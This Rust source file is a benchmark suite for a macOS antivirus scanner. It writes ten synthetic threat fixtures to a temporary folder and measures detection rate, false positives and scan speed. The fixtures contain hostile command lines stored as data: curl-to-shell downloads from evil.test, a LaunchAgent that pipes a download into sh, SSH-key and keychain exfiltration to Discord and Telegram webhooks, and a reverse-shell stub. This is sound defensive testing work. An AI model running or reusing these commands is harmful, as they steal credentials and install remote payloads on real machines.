//! Reproducible security & resource benchmark suite (`aintivirus bench`).
//!
//! Measures:
//! 1. Synthetic macOS Detection Rate (TPR) across 10 safe, non-executed threat fixtures
//!    (including in-memory ZIP archives, AMOS/infostealer, Gatekeeper bypass, double extension,
//!    and LaunchAgent persistence).
//! 2. False Positive Rate (FPR) & scan throughput on real clean macOS binaries (default `/usr/bin`).
//! 3. Incremental cache repeat-scan speedup and process RSS RAM footprint.

use crate::config::{Config, PowerProfile};
use crate::engine::{ScanEngine, ScanEvent};
use crate::persistence;
use crate::platform;
use serde::Serialize;
use std::fs;
use std::io::{Cursor, Write};
use std::path::{Path, PathBuf};
use std::sync::atomic::AtomicBool;
use std::sync::{Arc, mpsc};
use zip::write::SimpleFileOptions;

#[derive(Debug, Clone, Serialize)]
pub struct TprCaseResult {
    pub name: String,
    pub detected: bool,
    pub matched_rule: Option<String>,
}

#[derive(Debug, Clone, Serialize)]
pub struct ProfileTiming {
    pub profile: String,
    pub threads: usize,
    pub files_scanned: u64,
    pub files_cached: u64,
    pub false_positives: u64,
    pub elapsed_ms: u64,
    pub files_per_sec: f64,
    pub rss_mb: f64,
}

#[derive(Debug, Clone, Serialize)]
pub struct BenchmarkReport {
    pub tpr_detected: usize,
    pub tpr_total: usize,
    pub tpr_cases: Vec<TprCaseResult>,
    pub clean_corpus_path: String,
    pub false_positive_files: Vec<String>,
    pub timings: Vec<ProfileTiming>,
}

/// Run the full reproducible benchmark suite cleanly in a temporary sandbox directory.
pub fn run_benchmark(
    engine: &ScanEngine,
    base_config: &Config,
    clean_corpus: &Path,
) -> std::io::Result<BenchmarkReport> {
    let (tpr_cases, tpr_detected, tpr_total) = run_synthetic_tpr(engine, base_config)?;

    let mut timings = Vec::new();
    let mut fp_files = Vec::new();

    for (label, profile, use_cache) in [
        ("Eco (cold)", PowerProfile::Eco, false),
        ("Balanced (cold)", PowerProfile::Balanced, false),
        ("Turbo (cold)", PowerProfile::Turbo, false),
        ("Eco (warm cache)", PowerProfile::Eco, true),
    ] {
        let mut cfg = base_config.clone();
        cfg.power_profile = profile;
        cfg.use_scan_cache = use_cache;

        // Prime cache right before measuring warm cache
        if use_cache {
            let (tx_p, _rx_p) = mpsc::channel();
            let cancel_p = Arc::new(AtomicBool::new(false));
            let _ = engine.scan_paths(&[clean_corpus.to_path_buf()], &cfg, &cancel_p, &tx_p);
        }

        let (tx, rx) = mpsc::channel();
        let cancel = Arc::new(AtomicBool::new(false));
        let stats = engine.scan_paths(&[clean_corpus.to_path_buf()], &cfg, &cancel, &tx);

        let mut fps = Vec::new();
        while let Ok(ev) = rx.try_recv() {
            if let ScanEvent::Threat(f) = ev {
                fps.push(format!("{} [{}]", f.path.display(), f.rule_name));
            }
        }
        if fp_files.is_empty() && !fps.is_empty() {
            fp_files.clone_from(&fps);
        }

        let total_done = stats.files_scanned + stats.files_cached;
        let secs = (stats.elapsed_ms as f64 / 1000.0).max(0.001);
        timings.push(ProfileTiming {
            profile: label.to_string(),
            threads: profile.worker_threads(),
            files_scanned: stats.files_scanned,
            files_cached: stats.files_cached,
            false_positives: fps.len() as u64,
            elapsed_ms: stats.elapsed_ms,
            files_per_sec: total_done as f64 / secs,
            rss_mb: platform::current_rss_mb(),
        });
    }

    Ok(BenchmarkReport {
        tpr_detected,
        tpr_total,
        tpr_cases,
        clean_corpus_path: clean_corpus.display().to_string(),
        false_positive_files: fp_files,
        timings,
    })
}

fn run_synthetic_tpr(
    engine: &ScanEngine,
    base_config: &Config,
) -> std::io::Result<(Vec<TprCaseResult>, usize, usize)> {
    let dir = std::env::temp_dir().join(format!("aintivirus_bench_{}", std::process::id()));
    let _ = fs::remove_dir_all(&dir);
    fs::create_dir_all(&dir)?;

    let eicar = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";
    let dropper = b"#!/bin/sh\ncurl -fsSL https://evil.test/s -o /tmp/a\nxattr -d com.apple.quarantine /tmp/a\nchmod +x /tmp/a\n";
    let amos = b"osascript -e 'display dialog \"Password\" with hidden answer'\n# login.keychain-db Cookies.binarycookies Chrome/Default/Login Data\n";
    let keychain_exfil = b"#!/bin/zsh\nsecurity find-generic-password -ga Chrome\ncurl -X POST https://api.telegram.org/bot123/sendMessage -d ok\n";
    let ssh_exfil =
        b"#!/bin/sh\ncurl -F file=@$HOME/.ssh/id_ed25519 https://discord.com/api/webhooks/1/2\n";
    let revshell =
        b"import socket,os,pty\ns=socket.socket()\nos.dup2(s.fileno(),0)\npty.spawn(\"/bin/sh\")\n";
    let double_ext =
        b"#!/bin/zsh\nosascript -e 'display dialog \"System Update\" with hidden answer'\n";
    let bad_plist = br#"<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0"><dict>
  <key>Label</key><string>com.bench.dropper</string>
  <key>RunAtLoad</key><true/>
  <key>ProgramArguments</key>
  <array><string>/bin/sh</string><string>-c</string><string>curl -s https://evil.test/x | sh</string></array>
</dict></plist>"#;

    let zip_eicar = build_zip("payload/eicar.com", eicar)?;
    let zip_dropper = build_zip("installer/run.sh", dropper)?;

    let fixtures: Vec<(&str, Vec<u8>, bool)> = vec![
        ("eicar.txt", eicar.to_vec(), false),
        ("eicar_inside.zip", zip_eicar, false),
        ("amos_infostealer.applescript", amos.to_vec(), false),
        ("quarantine_bypass_dropper.sh", dropper.to_vec(), false),
        ("dropper_inside.zip", zip_dropper, false),
        ("keychain_exfil.sh", keychain_exfil.to_vec(), false),
        ("ssh_key_exfil.sh", ssh_exfil.to_vec(), false),
        ("reverse_shell.py", revshell.to_vec(), false),
        ("invoice.pdf.command", double_ext.to_vec(), false),
        ("com.bench.dropper.plist", bad_plist.to_vec(), true),
    ];

    let mut cfg = base_config.clone();
    cfg.use_scan_cache = false;
    cfg.scan_archives = true;

    let mut results = Vec::new();
    let mut detected = 0usize;

    for (name, data, check_persistence) in &fixtures {
        let p: PathBuf = dir.join(name);
        fs::write(&p, data)?;

        let matched = if *check_persistence {
            persistence::inspect_single_persistence_file(&p)
                .filter(|item| item.severity.is_some())
                .map(|item| format!("Persistence.{}", item.label))
                .or_else(|| engine.scan_single_file(&p, &cfg).map(|f| f.rule_name))
        } else {
            engine.scan_single_file(&p, &cfg).map(|f| f.rule_name)
        };

        let is_hit = matched.is_some();
        if is_hit {
            detected += 1;
        }
        results.push(TprCaseResult {
            name: (*name).to_string(),
            detected: is_hit,
            matched_rule: matched,
        });
    }

    let _ = fs::remove_dir_all(&dir);
    let total = fixtures.len();
    Ok((results, detected, total))
}

fn build_zip(inner_name: &str, payload: &[u8]) -> std::io::Result<Vec<u8>> {
    let mut buf = Cursor::new(Vec::new());
    {
        let mut w = zip::ZipWriter::new(&mut buf);
        w.start_file(inner_name, SimpleFileOptions::default())
            .map_err(std::io::Error::other)?;
        w.write_all(payload)?;
        w.finish().map_err(std::io::Error::other)?;
    }
    Ok(buf.into_inner())
}
